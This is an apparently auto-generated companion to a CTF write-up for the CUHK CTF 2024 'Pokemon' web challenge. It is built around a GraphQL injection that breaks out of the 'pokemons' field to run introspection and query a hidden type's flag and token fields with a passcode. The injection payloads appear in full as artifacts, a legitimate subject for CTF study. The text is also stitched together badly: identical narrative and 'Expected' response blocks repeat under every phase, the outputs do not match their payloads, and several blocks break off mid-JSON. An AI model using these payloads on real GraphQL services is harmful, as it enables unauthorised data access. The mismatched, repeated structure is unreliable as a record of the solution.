# Pokemon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-193BB34B454AC2F9`
> Repository: siunam321/CTF-Writeups
> Original path: CUHK-CTF-2024/Web-Exploitation/Pokemon/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/CUHK-CTF-2024/Web-Exploitation/Pokemon/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CUHK CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 3 solves / 483 points Author: @chemistrying Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 3 solves / 483 points Author: @chemistrying Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Pokemon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, cyberchef

## Phases

### enumeration: Enumeration

Index page: In here, we can add and compare different Pokemon characters' stats. Let's click on the "Add new Pokemon Comparator" button! After clicking on that button, we can enter a Pokemon's name, check its stats checkboxes, and click the "Add new Pokemon" button. Let's try Pokemon "Charizard": Then, we can click the "Compare!" button: Burp Suite HTTP history: After clicking the "Compare!" button, it'll send a POST request to /api/query with the following JSON object data: And the server respo

Documented artifact:
{
  "pokemons": [
    "Charizard"
  ],
  "compares": [
    "id",
    "type1",
    "type2",
    "abilities",
    "hp",
    "attack"
  ]
}

**Expected:** {
  "data": {
    [...]
    "injected_query": {
      "types": [
        {
          "name": "Pokemon"
        },
        [...]
        {
            "name":"Digimon0x0000298c"
        },
        [...]
        {
            "name":"Query"
        },
        [...]
      ]
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        {
          "name": "hello",
          "type": {
            "kind": "SCALAR",
            "name": "String"
          }
        },
        {
          "name": "bye",
          "type": {
            "kind": "SCALAR",
            "name": "String"
          }
        },
        {
          "name": "pokemon",
          "type": {
            "kind": "OBJECT",
            "name": "Pokemon"
          }
        },
        {
          "name": "digimOwOUwURawrn38408375018458385023841203489738570123",
          "type": {
            "kind": "OBJECT",
            "name": "Digimon0x000141a0"
          }
        }
      ],
      "name": "Query"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        [...]
        {
          "args": [
            {
              "name": "passcode",
              "type": {

### enumeration: Enumeration (command 2)

Index page: In here, we can add and compare different Pokemon characters' stats. Let's click on the "Add new Pokemon Comparator" button! After clicking on that button, we can enter a Pokemon's name, check its stats checkboxes, and click the "Add new Pokemon" button. Let's try Pokemon "Charizard": Then, we can click the "Compare!" button: Burp Suite HTTP history: After clicking the "Compare!" button, it'll send a POST request to /api/query with the following JSON object data: And the server respo

Documented artifact:
{
  "data": {
    "_1": {
      "abilities": "Blaze / Solar Power",
      "attack": 84,
      "hp": 78,
      "id": 6,
      "type1": "Fire",
      "type2": "Flying"
    }
  }
}

**Expected:** {
  "data": {
    [...]
    "injected_query": {
      "types": [
        {
          "name": "Pokemon"
        },
        [...]
        {
            "name":"Digimon0x0000298c"
        },
        [...]
        {
            "name":"Query"
        },
        [...]
      ]
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        {
          "name": "hello",
          "type": {
            "kind": "SCALAR",
            "name": "String"
          }
        },
        {
          "name": "bye",
          "type": {
            "kind": "SCALAR",
            "name": "String"
          }
        },
        {
          "name": "pokemon",
          "type": {
            "kind": "OBJECT",
            "name": "Pokemon"
          }
        },
        {
          "name": "digimOwOUwURawrn38408375018458385023841203489738570123",
          "type": {
            "kind": "OBJECT",
            "name": "Digimon0x000141a0"
          }
        }
      ],
      "name": "Query"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        [...]
        {
          "args": [
            {
              "name": "passcode",
              "type": {

### enumeration: Enumeration (command 3)

Index page: In here, we can add and compare different Pokemon characters' stats. Let's click on the "Add new Pokemon Comparator" button! After clicking on that button, we can enter a Pokemon's name, check its stats checkboxes, and click the "Add new Pokemon" button. Let's try Pokemon "Charizard": Then, we can click the "Compare!" button: Burp Suite HTTP history: After clicking the "Compare!" button, it'll send a POST request to /api/query with the following JSON object data: And the server respo

Documented artifact:
{
    _1: pokemon(name:"Charizard"") {
        id
        type1
        type2
        abilities
        hp
        attack
    }
}

**Expected:** {
  "data": {
    [...]
    "injected_query": {
      "types": [
        {
          "name": "Pokemon"
        },
        [...]
        {
            "name":"Digimon0x0000298c"
        },
        [...]
        {
            "name":"Query"
        },
        [...]
      ]
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        {
          "name": "hello",
          "type": {
            "kind": "SCALAR",
            "name": "String"
          }
        },
        {
          "name": "bye",
          "type": {
            "kind": "SCALAR",
            "name": "String"
          }
        },
        {
          "name": "pokemon",
          "type": {
            "kind": "OBJECT",
            "name": "Pokemon"
          }
        },
        {
          "name": "digimOwOUwURawrn38408375018458385023841203489738570123",
          "type": {
            "kind": "OBJECT",
            "name": "Digimon0x000141a0"
          }
        }
      ],
      "name": "Query"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        [...]
        {
          "args": [
            {
              "name": "passcode",
              "type": {

### exploitation: Exploitation

Armed with the above information, we can try to query digimOwOUwURawrn38408375018458385023841203489738570123 with argument passcode and name. But before we do that, we need to know the return object type Digimon0x000141a0's fields. Query object type Digimon0x000141a0's fields: Response: Oh! Object type Digimon0x000141a0 has field flag! Now we can finally query digimOwOUwURawrn38408375018458385023841203489738570123! Response: Huh? The flag is not here? If you remember, object type Digimon0x000141

Documented artifact:
{
  "pokemons": [
    "anything\"){id},injected_query:__type(name:\"Digimon0x000141a0\"){name,<REDACTED_FLAG>}}#"
  ],
  "compares": []
}

**Expected:** {
  "data": {
    [...]
    "injected_query": {
      "fields": [
        {
          "name": "id"
        },
        {
          "name": "name"
        },
        {
          "name": "level"
        },
        {
          "name": "type"
        },
        {
          "name": "attribute"
        },
        {
          "name": "description"
        },
        {
          "name": "flag"
        },
        {
          "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b"
        },
        {
          "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5"
        },
        {
          "name": "tokenb20e3fc8e392aeae90db75a40648ad4aa87d13830ef9eb80343b960130ec2d3e"
        }
      ],
      "name": "Digimon0x000141a0"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "flag": "Flag not here hahahahahaha"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        [...]
        {
          "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b"
        },
        {
          "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5"
        },

### exploitation: Exploitation (command 2)

Armed with the above information, we can try to query digimOwOUwURawrn38408375018458385023841203489738570123 with argument passcode and name. But before we do that, we need to know the return object type Digimon0x000141a0's fields. Query object type Digimon0x000141a0's fields: Response: Oh! Object type Digimon0x000141a0 has field flag! Now we can finally query digimOwOUwURawrn38408375018458385023841203489738570123! Response: Huh? The flag is not here? If you remember, object type Digimon0x000141

Documented artifact:
{
  "pokemons": [
    "anything\"){id},injected_query:digimOwOUwURawrn38408375018458385023841203489738570123(passcode:\"dish-percent-drop-brief\",name:\"Flagmon\"){flag}}#"
  ],
  "compares": []
}

**Expected:** {
  "data": {
    [...]
    "injected_query": {
      "fields": [
        {
          "name": "id"
        },
        {
          "name": "name"
        },
        {
          "name": "level"
        },
        {
          "name": "type"
        },
        {
          "name": "attribute"
        },
        {
          "name": "description"
        },
        {
          "name": "flag"
        },
        {
          "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b"
        },
        {
          "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5"
        },
        {
          "name": "tokenb20e3fc8e392aeae90db75a40648ad4aa87d13830ef9eb80343b960130ec2d3e"
        }
      ],
      "name": "Digimon0x000141a0"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "flag": "Flag not here hahahahahaha"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        [...]
        {
          "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b"
        },
        {
          "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5"
        },

### exploitation: Exploitation (command 3)

Armed with the above information, we can try to query digimOwOUwURawrn38408375018458385023841203489738570123 with argument passcode and name. But before we do that, we need to know the return object type Digimon0x000141a0's fields. Query object type Digimon0x000141a0's fields: Response: Oh! Object type Digimon0x000141a0 has field flag! Now we can finally query digimOwOUwURawrn38408375018458385023841203489738570123! Response: Huh? The flag is not here? If you remember, object type Digimon0x000141

Documented artifact:
{
  "pokemons": [
    "anything\"){id},injected_query:digimOwOUwURawrn38408375018458385023841203489738570123(passcode:\"dish-percent-drop-brief\",name:\"Flagmon\"){tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b}}#"
  ],
  "compares": []
}

**Expected:** {
  "data": {
    [...]
    "injected_query": {
      "fields": [
        {
          "name": "id"
        },
        {
          "name": "name"
        },
        {
          "name": "level"
        },
        {
          "name": "type"
        },
        {
          "name": "attribute"
        },
        {
          "name": "description"
        },
        {
          "name": "flag"
        },
        {
          "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b"
        },
        {
          "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5"
        },
        {
          "name": "tokenb20e3fc8e392aeae90db75a40648ad4aa87d13830ef9eb80343b960130ec2d3e"
        }
      ],
      "name": "Digimon0x000141a0"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "flag": "Flag not here hahahahahaha"
    }
  }
}
...
{
  "data": {
    [...]
    "injected_query": {
      "fields": [
        [...]
        {
          "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b"
        },
        {
          "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5"
        },

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `CUHK-CTF-2024/Web-Exploitation/Pokemon/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/CUHK-CTF-2024/Web-Exploitation/Pokemon/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
